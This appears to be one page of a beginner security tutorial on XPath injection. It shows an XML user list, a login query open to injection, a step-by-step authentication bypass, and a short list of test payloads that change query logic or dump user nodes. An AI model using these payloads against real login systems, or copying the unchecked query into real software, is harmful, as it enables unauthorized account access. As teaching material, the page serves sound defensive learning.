[Home](../README.md) / [All topics](README.md) / Injection

# XPath injection

> **In plain words:** Like SQL injection, but against data stored in XML.

## What it is

XPath is a language for finding items in an XML document. Think of it as SQL for XML trees. If user input goes into an XPath query without checks, an attacker can change the query.

## Example

The user list:

```xml
<users>
  <user><username>jeremy</username><password>cheesecake</password></user>
  <user><username>jessamy</username><password>tiramisu</password></user>
</users>
```

The login query:

```text
/users/user[username/text()='<USERNAME>' and password/text()='<PASSWORD>']
```

### Attack steps

1. A normal login checks both values:

```text
/users/user[username/text()='jeremy' and password/text()='cheesecake']
```

2. The attacker enters `jeremy' or '1'='1` as the username and leaves the password empty:

```text
/users/user[username/text()='jeremy' or '1'='1' and password/text()='']
```

3. `and` is evaluated before `or`, so the query matches `jeremy` without the password.

## Common test payloads

```text
' or '1'='1
' or ''='
'] | //user/*
'] | //user/*[contains(text(),'admin')]
```

---

Previous: [XML injection and XXE](12-xml-injection-xxe.md) | Next: [LDAP injection](14-ldap-injection.md)
